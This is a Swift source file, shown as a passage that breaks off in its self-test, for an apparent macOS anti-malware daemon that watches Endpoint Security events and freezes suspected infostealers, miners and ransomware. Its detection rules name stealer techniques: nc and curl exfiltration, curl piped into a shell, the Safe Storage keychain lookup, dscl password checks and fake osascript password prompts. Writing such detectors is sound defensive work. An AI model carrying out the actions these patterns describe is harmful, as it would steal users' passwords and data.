// deadfalld — Deadfall's behavior engine. Runs as root from a LaunchDaemon.
//
// Apple only grants the Endpoint Security entitlement to approved vendors, so we
// read the same event stream through Apple's own entitled client, /usr/bin/eslogger.
// eslogger refuses to run unless its responsible process (this binary) has
// Full Disk Access; the app walks the user through granting it.
//
// On a high-confidence hit the offending process group is frozen with SIGSTOP and
// an incident is appended to incidents.jsonl, which the app watches. The user then
// chooses to end the process or let it continue.

import Foundation
import Darwin
import Security

let supportDir = "/Library/Application Support/Deadfall"
let incidentsPath = supportDir + "/incidents.jsonl"
let statusPath = supportDir + "/status.json"
let watchedEvents = ["open", "close", "exec", "btm_launch_item_add", "xp_malware_detected",
                     "gatekeeper_user_override", "od_create_user", "screensharing_attach"]

// MARK: - Configuration (from the root-owned LaunchDaemon plist)

/// A program allowed to read something: by path (an app bundle or one executable), and by who signed it.
/// team "" means any signature or none, "*" means any developer signature, otherwise that exact team.
struct Allow {
    let path: String
    let team: String
    init(_ d: [String: Any]) { path = d["path"] as? String ?? ""; team = d["team"] as? String ?? "" }
    func matches(_ p: Proc) -> Bool {
        guard !path.isEmpty, p.exe == path || p.exe.hasPrefix(path.hasSuffix("/") ? path : path + "/") else { return false }
        return team.isEmpty || (team == "*" ? !p.teamID.isEmpty : team == p.teamID)
    }
}

/// Real files the user guarded: only the listed apps, and Apple's own services, may open them.
struct Guard {
    let label: String
    let root: String            // a file, or a folder ending in "/"
    let apps: [Allow]
    let anySigned: Bool         // any developer-signed app may read it too (the keychain: many apps use it)
}

func jsonArg(_ s: String) -> [String: Any] {
    (try? JSONSerialization.jsonObject(with: Data(s.utf8))) as? [String: Any] ?? [:]
}

struct Config {
    var home = ""
    var uid: uid_t = 0
    var bundle = "local.deadfall.app"
    var decoys = Set<String>()
    var guards: [Guard] = []
    var trusted: [Allow] = []           // apps the user trusts to read decoys and guarded files, such as backup tools
    var response = "freeze"             // what a freezing rule does: freeze, end, or alert
    var endAfter: TimeInterval = 0      // end a frozen process nobody answered for after this long; 0 never
    var alertUntil: TimeInterval = 0    // learning mode: alert only until this time (seconds since 1970)
    var selftest = false
    var checkConfig = false

    init(_ argv: [String]) {
        var i = 1
        while i < argv.count {
            let value = i + 1 < argv.count ? argv[i + 1] : ""
            switch argv[i] {
            case "--home": home = value; i += 1
            case "--uid": uid = uid_t(value) ?? 0; i += 1
            case "--bundle": bundle = value; i += 1
            case "--decoy": decoys.insert(value); i += 1
            case "--guard":
                let d = jsonArg(value)
                if let root = d["root"] as? String, !root.isEmpty {
                    guards.append(Guard(label: d["label"] as? String ?? "guarded file", root: root,
                                        apps: (d["apps"] as? [[String: Any]] ?? []).map(Allow.init), anySigned: d["anySigned"] as? Bool ?? false))
                }
                i += 1
            case "--trust": trusted.append(Allow(jsonArg(value))); i += 1
            case "--response": if ["freeze", "end", "alert"].contains(value) { response = value }; i += 1
            case "--end-after": endAfter = TimeInterval(value) ?? 0; i += 1
            case "--alert-until": alertUntil = TimeInterval(value) ?? 0; i += 1
            case "--selftest": selftest = true
            case "--check-config": checkConfig = true
            default: break
            }
            i += 1
        }
    }
}

// MARK: - Event model (field names follow es_message_t, as eslogger documents)

struct Proc {
    var pid: Int32 = 0
    var exe = ""
    var teamID = ""
    var platform = false

    init(_ d: [String: Any]?) {
        guard let d else { return }
        pid = Int32(truncatingIfNeeded: (d["audit_token"] as? [String: Any])?["pid"] as? Int ?? 0)
        exe = (d["executable"] as? [String: Any])?["path"] as? String ?? ""
        teamID = d["team_id"] as? String ?? ""
        platform = d["is_platform_binary"] as? Bool ?? false
    }
    init(pid: Int32, exe: String, teamID: String = "", platform: Bool = false) {
        self.pid = pid; self.exe = exe; self.teamID = teamID; self.platform = platform
    }
    var name: String { (exe as NSString).lastPathComponent }
}

enum Severity: String { case critical, high, medium, low }

struct Verdict {
    var rule: String
    var severity: Severity
    var title: String
    var detail: String
    var freeze: Bool
    var target = ""
}

/// Finds the first "path" string anywhere in a JSON value. Event payloads nest
/// file paths differently per event type and schema version.
func firstPath(_ v: Any?) -> String? {
    if let d = v as? [String: Any] {
        if let p = d["path"] as? String { return p }
        for (_, x) in d { if let p = firstPath(x) { return p } }
    } else if let a = v as? [Any] {
        for x in a { if let p = firstPath(x) { return p } }
    }
    return nil
}

/// Team ID for code signed through Apple, "apple" for Apple's own, "adhoc" for ad-hoc,
/// "self-signed" for a certificate Apple didn't issue (or a broken signature), nil when unsigned.
func signer(_ path: String) -> String? {
    var code: SecStaticCode?
    guard SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code else { return nil }
    var info: CFDictionary?
    guard SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess,
          let d = info as? [String: Any], d[kSecCodeInfoIdentifier as String] != nil else { return nil }
    func satisfies(_ r: String) -> Bool {
        var req: SecRequirement?
        return SecRequirementCreateWithString(r as CFString, [], &req) == errSecSuccess
            && SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSDoNotValidateResources), req) == errSecSuccess
    }
    let flags = (d[kSecCodeInfoFlags as String] as? NSNumber)?.uint32Value ?? 0
    if flags & 0x2 != 0 { return "adhoc" }
    if let team = d[kSecCodeInfoTeamIdentifier as String] as? String, satisfies("anchor apple generic") { return team }
    return satisfies("anchor apple") ? "apple" : "self-signed"
}

// MARK: - Behavior rules

struct Engine {
    let cfg: Config
    let writes = WriteWatch()

    // Spotlight, Time Machine, Quick Look, XProtect and iCloud's sync daemons read every file in their reach.
    // Trusted only when they run from the sealed, read-only system volume.
    static let sealedRoots = ["/System/", "/usr/libexec/", "/usr/sbin/", "/Library/Apple/"]
    static let indexers = ["mds", "mdworker", "mdsync", "corespotlightd", "backupd",
                           "com.apple.quicklook.ThumbnailsAgent", "QuickLookUIService", "XProtect",
                           "bird", "cloudd", "fileproviderd", "revisiond"]

    // Apple-signed tools that infostealers drive to copy and pack stolen files.
    static let stealerTools: Set<String> = ["osascript", "cp", "ditto", "sqlite3", "zip", "python3", "perl",
                                            "ruby", "curl", "cat", "tar", "rsync", "base64", "scp", "nc",
                                            "bash", "sh", "zsh", "dash", "node", "mv", "ln"]

    // Credential stores: only the browser that owns them should read them.
    struct Store { let label: String; let root: String; let teams: Set<String>; let app: String }
    static let stores: [Store] = [
        .init(label: "Chrome", root: "Library/Application Support/Google/Chrome/", teams: ["EQHXZ8M8AV"], app: "/Applications/Google Chrome"),
        .init(label: "Brave", root: "Library/Application Support/BraveSoftware/", teams: ["KL8N8XSYF4"], app: "/Applications/Brave Browser"),
        .init(label: "Edge", root: "Library/Application Support/Microsoft Edge/", teams: ["UBF8T346G9"], app: "/Applications/Microsoft Edge"),
        .init(label: "Vivaldi", root: "Library/Application Support/Vivaldi/", teams: ["4XF3XNRN6Y"], app: "/Applications/Vivaldi"),
        .init(label: "Opera", root: "Library/Application Support/com.operasoftware.Opera/", teams: ["A2P9LX4JPN"], app: "/Applications/Opera"),
        .init(label: "Firefox", root: "Library/Application Support/Firefox/Profiles/", teams: ["43AQ936H96"], app: "/Applications/Firefox"),
        .init(label: "Safari", root: "Library/Containers/com.apple.Safari/Data/Library/Cookies/", teams: [], app: "/Applications/Safari"),
    ]
    static let credentialFiles = ["/Login Data", "/Cookies", "/Web Data", "/Local State", "/Local Extension Settings/",
                                  "/logins.json", "/key4.db", "/cookies.sqlite", "Cookies.binarycookies"]

    // Mining software and the settings every miner is started with: a stratum pool address or a donation level.
    static let minerNames: Set<String> = ["xmrig", "xmr-stak", "minerd", "cpuminer", "ccminer", "nbminer", "t-rex", "lolminer",
                                          "phoenixminer", "ethminer", "nanominer", "srbminer-multi", "gminer", "teamredminer"]
    static let minerFlags = ["stratum+tcp://", "stratum+ssl://", "stratum2+tcp://", "--donate-level"]

    func isTrustedIndexer(_ p: Proc) -> Bool {
        p.platform && Self.sealedRoots.contains { p.exe.hasPrefix($0) } && Self.indexers.contains { p.name.hasPrefix($0) }
    }

    func evaluate(_ msg: [String: Any]) -> (Proc, Verdict)? {
        guard let event = msg["event"] as? [String: Any] else { return nil }
        let actor = Proc(msg["process"] as? [String: Any])

        if let open = event["open"] as? [String: Any], let path = firstPath(open["file"]) {
            return onOpen(actor, path).map { (actor, $0) }
        }
        if let close = event["close"] as? [String: Any], close["modified"] as? Bool == true,
           let path = firstPath(close["target"]) {
            return onWrite(actor, path).map { (actor, $0) }
        }
        if let exec = event["exec"] as? [String: Any] {
            let target = Proc(exec["target"] as? [String: Any])
            let args = exec["args"] as? [String] ?? []
            return onExec(target, args).map { (target, $0) }
        }
        if let btm = event["btm_launch_item_add"] as? [String: Any] {
            return (actor, onPersistence(btm))
        }
        if let xp = event["xp_malware_detected"] as? [String: Any] {
            let what = xp["malware_identifier"] as? String ?? "malware"
            let path = xp["detected_path"] as? String ?? firstPath(xp) ?? ""
            return (actor, Verdict(rule: "xprotect", severity: .critical, title: "XProtect found \(what)",
                                   detail: "Apple's built-in scanner flagged \(path).", freeze: false, target: path))
        }
        if let gk = event["gatekeeper_user_override"] as? [String: Any] {
            let path = firstPath(gk) ?? "an app"
            return (actor, Verdict(rule: "gatekeeper-override", severity: .medium, title: "Gatekeeper warning bypassed",
                                   detail: "\(path) was opened after macOS warned it was unverified. Fake installers rely on this.",
                                   freeze: false, target: path))
        }
        if let od = event["od_create_user"] as? [String: Any] {
            let user = od["user_name"] as? String ?? "unknown"
            return (actor, Verdict(rule: "new-user", severity: .high, title: "New user account created",
                                   detail: "\(actor.exe) created the account “\(user)”.", freeze: false))
        }
        if let ss = event["screensharing_attach"] as? [String: Any] {
            let from = ss["source_address"] as? String ?? "an unknown address"
            return (actor, Verdict(rule: "screen-sharing", severity: .high, title: "Someone started viewing this screen",
                                   detail: "A screen sharing session attached from \(from).", freeze: false))
        }
        return nil
    }

    func onOpen(_ p: Proc, _ path: String) -> Verdict? {
        guard !isTrustedIndexer(p), !cfg.trusted.contains(where: { $0.matches(p) }) else { return nil }
        if cfg.decoys.contains(path) {
            return Verdict(rule: "decoy", severity: .critical, title: "\(p.name) took the bait",
                           detail: "It opened a decoy that nothing legitimate on this Mac uses. Infostealers sweep this exact location.",
                           freeze: true, target: path)
        }
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        for s in Self.stores where path.hasPrefix(home + s.root) && Self.credentialFiles.contains(where: path.contains) {
            if s.teams.contains(p.teamID) { return nil }
            if !p.teamID.isEmpty && p.exe.hasPrefix(s.app) { return nil }            // signed browser build we don't know yet
            if p.platform && !Self.stealerTools.contains(p.name) { return nil }      // Apple system services
            return Verdict(rule: "browser-credentials", severity: .critical, title: "\(p.name) read \(s.label) passwords or cookies",
                           detail: "\(p.exe) opened \(s.label)'s credential store. Only \(s.label) itself should read it.",
                           freeze: true, target: path)
        }
        for g in cfg.guards where path == g.root || (g.root.hasSuffix("/") && path.hasPrefix(g.root)) {
            if p.platform && !Self.stealerTools.contains(p.name) { return nil }      // Apple system services
            if g.apps.contains(where: { $0.matches(p) }) { return nil }
            if g.anySigned && !p.teamID.isEmpty { return nil }
            let who = g.apps.isEmpty ? (g.anySigned ? "signed apps and Apple's own services" : "Apple's own services")
                                     : g.apps.map { (($0.path as NSString).lastPathComponent as NSString).deletingPathExtension }.joined(separator: ", ")
            return Verdict(rule: "guarded-file", severity: .critical, title: "\(p.name) read your \(g.label)",
                           detail: "\(p.exe) opened \(path). You guarded it so only \(who) may read it.", freeze: true, target: path)
        }
        return nil
    }

    func onExec(_ t: Proc, _ args: [String]) -> Verdict? {
        let a = args.dropFirst().joined(separator: " ")
        let al = a.lowercased()
        func hit(_ rule: String, _ sev: Severity, _ title: String, _ detail: String, freeze: Bool) -> Verdict {
            Verdict(rule: rule, severity: sev, title: title, detail: detail, freeze: freeze, target: t.exe)
        }
        if Self.minerNames.contains(t.name.lowercased()) || Self.minerFlags.contains(where: al.contains) {
            return hit("crypto-miner", .high, "A crypto miner started",
                       "\(t.name) started with crypto-mining settings. Miners burn your CPU and battery to earn money for someone else.", freeze: true)
        }
        switch t.name {
        case "osascript":
            if al.contains("display dialog") && (al.contains("hidden answer") || al.contains("password")) {
                return hit("fake-password-prompt", .critical, "A script is asking for your password",
                           "osascript is showing a password dialog. Infostealers use this to capture your login password.", freeze: true)
            }
            if al.contains("application \"finder\"") && al.contains("duplicate") {
                return hit("finder-file-grab", .high, "A script is copying your files through Finder",
                           "osascript is telling Finder to duplicate files, the way file-grabbing stealers collect documents.", freeze: true)
            }
        case "dscl":
            if al.contains("authonly") {
                return hit("password-check", .critical, "A program is testing your login password",
                           "dscl authonly was run. Stealers use it to confirm a captured password before using it.", freeze: true)
            }
        case "security":
            if al.contains("find-generic-password") && al.contains("safe storage") {
                return hit("browser-key", .critical, "A program asked for your browser's encryption key",
                           "The Safe Storage key decrypts saved browser passwords and cookies.", freeze: true)
            }
        case "curl":
            let uploads = a.contains(" -F ") || a.hasPrefix("-F ") || a.contains("--form") || a.contains("--data-binary") || a.contains(" -T ")
            let packed = a.contains("@/tmp/") || a.contains("@/private/tmp/") || a.contains("@/Users/Shared/") || al.contains(".zip")
            if uploads && packed {
                return hit("archive-upload", .high, "A packed archive is being uploaded",
                           "curl is sending an archive from a temporary folder, a common last step of data theft.", freeze: true)
            }
        case "killall", "pkill":
            if a.contains("Terminal") {
                return hit("terminal-killed", .medium, "A script closed Terminal",
                           "Malicious install commands often close Terminal to hide what ran.", freeze: false)
            }
        case "spctl":
            if al.contains("master-disable") || al.contains("global-disable") {
                return hit("gatekeeper-off", .high, "Gatekeeper is being turned off",
                           "Turning off Gatekeeper lets unsigned apps run without warning.", freeze: false)
            }
        case "sh", "bash", "zsh", "dash":
            let fetches = al.contains("curl") || al.contains("wget")
            let piped = al.range(of: #"\|\s*(ba|z|da)?sh\b"#, options: .regularExpression) != nil
            let decoded = al.range(of: #"base64\s+(-d|-D|--decode)"#, options: .regularExpression) != nil
            if args.contains("-c") && ((fetches && piped) || (decoded && piped)) {
                return hit("pipe-to-shell", .medium, "A downloaded script was piped straight into a shell",
                           "Paste-this-into-Terminal attacks run this way. If you didn't just run an installer, end it.", freeze: false)
            }
        default: break
        }
        // Unsigned code (no developer identity) launched from shared or hidden places.
        if !t.platform && t.teamID.isEmpty {
            if ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: t.exe.hasPrefix) {
                return hit("unsigned-temp", .medium, "Unsigned program started from a shared folder",
                           "\(t.exe) has no developer signature and runs from a folder any process can write to.", freeze: false)
            }
            let dir = (t.exe as NSString).deletingLastPathComponent
            if dir == cfg.home && t.name.hasPrefix(".") {
                return hit("hidden-home-binary", .high, "Hidden program started from your home folder",
                           "\(t.exe) is a hidden, unsigned program, a known macOS backdoor pattern.", freeze: true)
            }
        }
        return nil
    }

    /// Folders that hold the user's own files, the ones ransomware encrypts.
    var protectedRoots: [String] {
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        return ["Documents/", "Desktop/", "Pictures/", "Library/Mobile Documents/com~apple~CloudDocs/"].map { home + $0 }
    }

    func onWrite(_ p: Proc, _ path: String) -> Verdict? {
        guard protectedRoots.contains(where: path.hasPrefix),
              !path.contains("/."), !path.contains("/node_modules/"), !path.hasSuffix(".c9r"),   // dev folders, Cryptomator vaults
              !p.platform || WriteWatch.scriptable.contains(p.name),
              WriteWatch.looksEncrypted(path) else { return nil }
        let n = writes.record(p.pid, path)
        guard n >= WriteWatch.threshold else { return nil }
        writes.forget(p.pid)
        return Verdict(rule: "ransomware", severity: .critical, title: "\(p.name) is encrypting your files",
                       detail: "It rewrote \(n) of your files with unreadable, random-looking data in under \(Int(WriteWatch.window)) seconds, the way ransomware works. It was frozen before it reached the rest.",
                       freeze: true, target: path)
    }

    func onPersistence(_ btm: [String: Any]) -> Verdict {
        let exe = btm["executable_path"] as? String ?? ""
        let url = (btm["item"] as? [String: Any])?["item_url"] as? String ?? ""
        let by = Proc(btm["instigator"] as? [String: Any])
        let shown = exe.isEmpty ? url : exe
        let risky = ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: shown.hasPrefix)
            || shown.contains("/.")
            || (!exe.isEmpty && [nil, "adhoc", "self-signed"].contains(signer(exe)))
        return Verdict(rule: "persistence", severity: risky ? .high : .medium, title: "New startup item",
                       detail: "\(shown) will now start automatically" + (by.exe.isEmpty ? "." : ", added by \(by.name)."),
                       freeze: false, target: shown)
    }
}

// MARK: - Ransomware

/// Counts, per process, files in the user's folders that were just written and now read as ciphertext.
final class WriteWatch {
    static let window: TimeInterval = 20
    static let threshold = 8
    /// Apple tools a ransomware script can drive. Other Apple processes (Photos, iCloud) are trusted.
    static let scriptable: Set<String> = ["openssl", "python3", "perl", "ruby", "osascript", "node", "bash", "sh", "zsh"]
    /// File formats that are compressed by design, so high entropy is normal. Checked against the first bytes.
    static let magics: [[UInt8]] = [
        [0x50, 0x4B], [0x1F, 0x8B], [0x89, 0x50, 0x4E, 0x47], [0xFF, 0xD8, 0xFF], [0x37, 0x7A, 0xBC, 0xAF],
        [0xFD, 0x37, 0x7A, 0x58, 0x5A], [0x28, 0xB5, 0x2F, 0xFD], [0x1A, 0x45, 0xDF, 0xA3], [0x49, 0x49, 0x2A, 0x00],
        [0x4D, 0x4D, 0x00, 0x2A], [0xCF, 0xFA, 0xED, 0xFE], [0xCA, 0xFE, 0xBA, 0xBE],
    ] + ["%PDF", "GIF8", "RIFF", "OggS", "fLaC", "ID3", "Rar!", "BZh", "bplist", "SQLite format 3", "encrcdsa", "8BPS", "wOF"]
        .map { Array($0.utf8) }

    private var seen: [Int32: [String: Date]] = [:]

    /// Records a ciphertext write and returns how many distinct files this process wrote in the window.
    func record(_ pid: Int32, _ path: String, now: Date = Date()) -> Int {
        if seen.count > 512 { seen = seen.filter { $0.value.values.contains { now.timeIntervalSince($0) < Self.window } } }
        var files = seen[pid, default: [:]].filter { now.timeIntervalSince($0.value) < Self.window }
        files[path] = now
        seen[pid] = files
        return files.count
    }

    func forget(_ pid: Int32) { seen[pid] = nil }

    static func looksEncrypted(_ path: String) -> Bool {
        let fd = Darwin.open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
        guard fd >= 0 else { return false }
        defer { close(fd) }
        var st = stat()
        guard fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG else { return false }
        var buf = [UInt8](repeating: 0, count: 4096)
        let n = read(fd, &buf, buf.count)
        guard n >= 2048 else { return false }            // entropy of fewer bytes is too noisy
        let head = buf.prefix(n)
        if magics.contains(where: head.starts(with:)) || head.dropFirst(4).starts(with: Array("ftyp".utf8)) { return false }
        return entropy(head) > 7.8                        // random data scores ~7.95 at 4 KB; text and code score under 6
    }

    static func entropy(_ bytes: ArraySlice<UInt8>) -> Double {
        var counts = [Int](repeating: 0, count: 256)
        for b in bytes { counts[Int(b)] += 1 }
        let n = Double(bytes.count)
        return counts.reduce(0.0) { $1 == 0 ? $0 : $0 - Double($1) / n * log2(Double($1) / n) }
    }
}

// MARK: - Response

let protectedApps: Set<String> = ["Finder", "Dock", "WindowServer", "loginwindow", "SystemUIServer", "launchd",
                                  "kernel_task", "Terminal", "iTerm2", "Ghostty", "Warp", "deadfalld", "eslogger"]

func execPath(_ pid: Int32) -> String {
    var buf = [CChar](repeating: 0, count: 4096)
    return proc_pidpath(pid, &buf, UInt32(buf.count)) > 0 ? String(cString: buf) : ""
}

func pids(named name: String) -> [Int32] {
    var list = [Int32](repeating: 0, count: 8192)
    let n = proc_listallpids(&list, Int32(list.count * MemoryLayout<Int32>.size))
    return list.prefix(Int(max(n, 0))).filter { $0 > 0 && (execPath($0) as NSString).lastPathComponent == name }
}

var frozenGroups = Set<Int32>()

/// Freezes the offender. Returns (froze, id, scope) where scope is "group" or "process".
func freeze(_ p: Proc) -> (Bool, Int32, String) {
    if p.name == "Finder" {
        // AppleScript drives Finder to grab files; freeze the scripts, not the desktop.
        var any = false
        for s in pids(named: "osascript") { let g = getpgid(s); if g > 1, killpg(g, SIGSTOP) == 0 { any = true; frozenGroups.insert(g) } }
        return (any, 0, "scripts")
    }
    guard p.pid > 1, !protectedApps.contains(p.name) else { return (false, p.pid, "process") }
    // The pid must still be the program the event named, or it exited and the number was reused.
    guard (execPath(p.pid) as NSString).lastPathComponent == p.name else { return (false, p.pid, "process") }
    let group = getpgid(p.pid)
    guard group > 1, group != getpgrp() else { return (false, p.pid, "process") }
    let leader = (execPath(group) as NSString).lastPathComponent
    if protectedApps.contains(leader) {                        // shares a group with something we must not stop
        return (kill(p.pid, SIGSTOP) == 0, p.pid, "process")
    }
    frozenGroups.insert(group)
    return (killpg(group, SIGSTOP) == 0, group, "group")
}

let iso = ISO8601DateFormatter()

/// Appends as root without following a symlink planted in place of the log.
func append(_ path: String, _ data: Data) {
    let fd = Darwin.open(path, O_WRONLY | O_APPEND | O_CREAT | O_NOFOLLOW | O_CLOEXEC, 0o644)
    guard fd >= 0 else { return }
    defer { close(fd) }
    _ = data.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
}

/// Root writes here, so it must be a real directory only root can write to.
func supportDirIsSafe() -> Bool {
    var st = stat()
    return lstat(supportDir, &st) == 0 && st.st_mode & S_IFMT == S_IFDIR && st.st_uid == 0 && st.st_mode & 0o022 == 0
}

func writeStatus(_ state: String, _ message: String = "") {
    let d: [String: Any] = ["state": state, "message": message, "pid": getpid(), "time": iso.string(from: Date())]
    guard let data = try? JSONSerialization.data(withJSONObject: d) else { return }
    FileManager.default.createFile(atPath: statusPath, contents: data, attributes: [.posixPermissions: 0o644])
}

func consoleUID(_ fallback: uid_t) -> uid_t {
    var st = stat()
    return stat("/dev/console", &st) == 0 && st.st_uid != 0 ? st.st_uid : fallback
}

func surfaceApp(_ cfg: Config) {
    let p = Process()
    p.executableURL = URL(fileURLWithPath: "/bin/launchctl")
    p.arguments = ["asuser", String(consoleUID(cfg.uid)), "/usr/bin/open", "-b", cfg.bundle]
    try? p.run()
}

/// What a freezing rule does right now: the user's choice, or alert only while learning mode lasts.
func responseMode(_ cfg: Config, _ now: Date = Date()) -> String {
    now.timeIntervalSince1970 < cfg.alertUntil ? "alert" : cfg.response
}

/// Ends what freeze() stopped. SIGKILL works on stopped processes.
func end(_ scope: String, _ id: Int32) {
    switch scope {
    case "group": killpg(id, SIGKILL)
    case "scripts": for s in pids(named: "osascript") { let g = getpgid(s); if g > 1 { killpg(g, SIGKILL) } }
    default: kill(id, SIGKILL)
    }
}

func stillFrozen(_ pid: Int32) -> Bool {
    var info = proc_bsdinfo()
    let size = Int32(MemoryLayout<proc_bsdinfo>.size)
    return proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, size) == size && info.pbi_status == UInt32(SSTOP)
}

func record(_ fields: [String: Any]) {
    if var data = try? JSONSerialization.data(withJSONObject: fields) {
        data.append(0x0A)
        append(incidentsPath, data)
    }
}

func respond(_ cfg: Config, _ p: Proc, _ v: Verdict) {
    var froze = false, id = p.pid, scope = "process"
    let repeatHit = frozenGroups.contains(getpgid(p.pid))
    let mode = responseMode(cfg)
    if v.freeze && mode != "alert" { (froze, id, scope) = freeze(p) }
    if froze && mode == "end" { end(scope, id) }
    let incident = UUID().uuidString
    let action = froze ? (mode == "end" ? "ended" : "frozen") : (v.freeze && mode != "alert" ? "freeze-failed" : "alert")
    var fields: [String: Any] = [
        "id": incident, "time": iso.string(from: Date()), "severity": v.severity.rawValue,
        "rule": v.rule, "title": v.title, "detail": v.detail, "pid": p.pid, "pgid": id, "scope": scope,
        "exe": p.exe, "team": p.teamID, "platform": p.platform, "target": v.target, "action": action,
    ]
    record(fields)
    if action == "frozen" && cfg.endAfter > 0 {
        // Nobody answered in time: end it, and say so with a line the app reads as this incident's outcome.
        DispatchQueue.global().asyncAfter(deadline: .now() + cfg.endAfter) {
            guard scope == "scripts" || stillFrozen(id) else { return }      // resumed by the user, or already gone
            end(scope, id)
            fields["id"] = UUID().uuidString
            fields["time"] = iso.string(from: Date())
            fields["rule"] = "auto-end"
            fields["severity"] = Severity.low.rawValue
            fields["target"] = incident
            fields["action"] = "ended"
            record(fields)
        }
    }
    if (v.severity == .critical || v.severity == .high) && !repeatHit { surfaceApp(cfg) }
}

// MARK: - Stream

/// Byte patterns that make a line worth decoding. Everything else is skipped with memmem,
/// which keeps the cost of watching every file open on the system low.
func needles(_ cfg: Config) -> [[UInt8]] {
    var n = Array(cfg.decoys) + cfg.guards.map(\.root) + Engine.credentialFiles + watchedEvents.filter { !["open", "close"].contains($0) }.map { "\"\($0)\"" }
    n += n.map { $0.replacingOccurrences(of: "/", with: "\\/") }            // JSON may escape slashes
    return Array(Set(n)).map { Array($0.utf8) }
}

func interesting(_ line: UnsafePointer<CChar>, _ len: Int, _ needles: [[UInt8]]) -> Bool {
    for n in needles where n.withUnsafeBytes({ memmem(line, len, $0.baseAddress, n.count) != nil }) { return true }
    return false
}

/// Close events matter only when they land in the user's folders.
func writeNeedles(_ e: Engine) -> (close: [[UInt8]], roots: [[UInt8]]) {
    let roots = e.protectedRoots + e.protectedRoots.map { $0.replacingOccurrences(of: "/", with: "\\/") }
    return ([Array("\"close\"".utf8)], roots.map { Array($0.utf8) })
}

func run(_ cfg: Config) -> Never {
    try? FileManager.default.createDirectory(atPath: supportDir, withIntermediateDirectories: true,
                                             attributes: [.posixPermissions: 0o755])
    guard supportDirIsSafe() else {
        FileHandle.standardError.write("deadfalld: \(supportDir) is not a root-owned directory; refusing to write there\n".data(using: .utf8)!)
        sleep(10); exit(78)
    }
    let engine = Engine(cfg: cfg)
    let pats = needles(cfg), writePats = writeNeedles(engine)

    let es = Process()
    es.executableURL = URL(fileURLWithPath: "/usr/bin/eslogger")
    es.arguments = watchedEvents
    let out = Pipe(), err = Pipe()
    es.standardOutput = out
    es.standardError = err
    do { try es.run() } catch { writeStatus("error", "\(error)"); sleep(10); exit(1) }
    writeStatus("starting")
    var errText = ""
    DispatchQueue.global().async {
        errText = String(decoding: err.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
    }
    DispatchQueue.global().asyncAfter(deadline: .now() + 3) { if es.isRunning { writeStatus("running") } }

    guard let fp = fdopen(out.fileHandleForReading.fileDescriptor, "r") else { exit(1) }
    var buf: UnsafeMutablePointer<CChar>?
    var cap = 0
    while true {
        let n = getline(&buf, &cap, fp)
        if n < 0 { break }
        guard let line = buf, interesting(line, n, pats)
                || (interesting(line, n, writePats.close) && interesting(line, n, writePats.roots)) else { continue }
        let data = Data(bytes: line, count: n)
        guard let msg = (try? JSONSerialization.jsonObject(with: data)) as? [String: Any],
              let (proc, verdict) = engine.evaluate(msg), proc.pid != getpid(), proc.pid != es.processIdentifier
        else { continue }
        respond(cfg, proc, verdict)
    }

    es.waitUntilExit()
    usleep(200_000)
    let lower = errText.lowercased()
    if lower.contains("full disk access") || lower.contains("not permitted") || lower.contains("tcc") {
        writeStatus("needs-full-disk-access", errText.trimmingCharacters(in: .whitespacesAndNewlines))
    } else {
        writeStatus("error", errText.isEmpty ? "eslogger exited (\(es.terminationStatus))" : errText)
    }
    sleep(10)              // launchd's KeepAlive restarts us; don't spin while access is missing
    exit(1)
}

// MARK: - Self-test (no root needed): `deadfalld --selftest`

func selftest() -> Never {
    var cfg = Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials"])
    cfg.uid = 501
    let e = Engine(cfg: cfg)
    func open(_ exe: String, _ path: String, team: String = "", platform: Bool = false) -> Verdict? {
        e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform],
                    "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1
    }
    func exec(_ exe: String, _ args: [String], team: String = "", platform: Bool = true) -> Verdict? {
        e.evaluate(["process": ["audit_token": ["pid": 1], "executable": ["path": "/bin/zsh"]],
                    "event": ["exec": ["target": ["audit_token": ["pid": 4242], "executable": ["path": exe],
                                                  "team_id": team, "is_platform_binary": platform], "args": args]]])?.1
    }
    let chrome = "/Users/u/Library/Application Support/Google/Chrome/Default/Login Data"

    // Decoys
    precondition(open("/usr/bin/osascript", "/Users/u/.aws/credentials", platform: true)?.rule == "decoy")
    precondition(open("/tmp/evil", "/Users/u/.aws/credentials")?.freeze == true)
    precondition(open("/System/Library/Frameworks/CoreServices.framework/mdworker_shared", "/Users/u/.aws/credentials", platform: true) == nil)
    precondition(open("/tmp/mdworker", "/Users/u/.aws/credentials")?.rule == "decoy", "indexer name outside the sealed volume is not trusted")
    precondition(open("/System/Library/PrivateFrameworks/CloudDocsDaemon.framework/Versions/A/Support/bird", "/Users/u/.aws/credentials", platform: true) == nil,
                 "iCloud Drive syncing bait you placed in Documents isn't a theft")
    // Browser credential stores
    precondition(open("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", chrome, team: "EQHXZ8M8AV") == nil)
    precondition(open("/usr/bin/sqlite3", chrome, platform: true)?.rule == "browser-credentials")
    precondition(open("/Users/u/Downloads/Installer.app/Contents/MacOS/Installer", chrome)?.freeze == true)
    precondition(open("/usr/libexec/someappleservice", chrome, platform: true) == nil)
    precondition(open("/usr/bin/sqlite3", "/Users/u/Library/Application Support/Google/Chrome/Default/History", platform: true) == nil)
    // Guarded files, trusted apps and responses
    let g = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials",
        "--guard", #"{"label":"Exodus wallet","root":"/Users/u/Library/Application Support/Exodus/","apps":[{"path":"/Applications/Exodus.app","team":"*"}]}"#,
        "--guard", #"{"label":"login keychain","root":"/Users/u/Library/Keychains/","apps":[],"anySigned":true}"#,
        "--trust", #"{"path":"/Applications/Backup.app","team":"BACKUP1234"}"#,
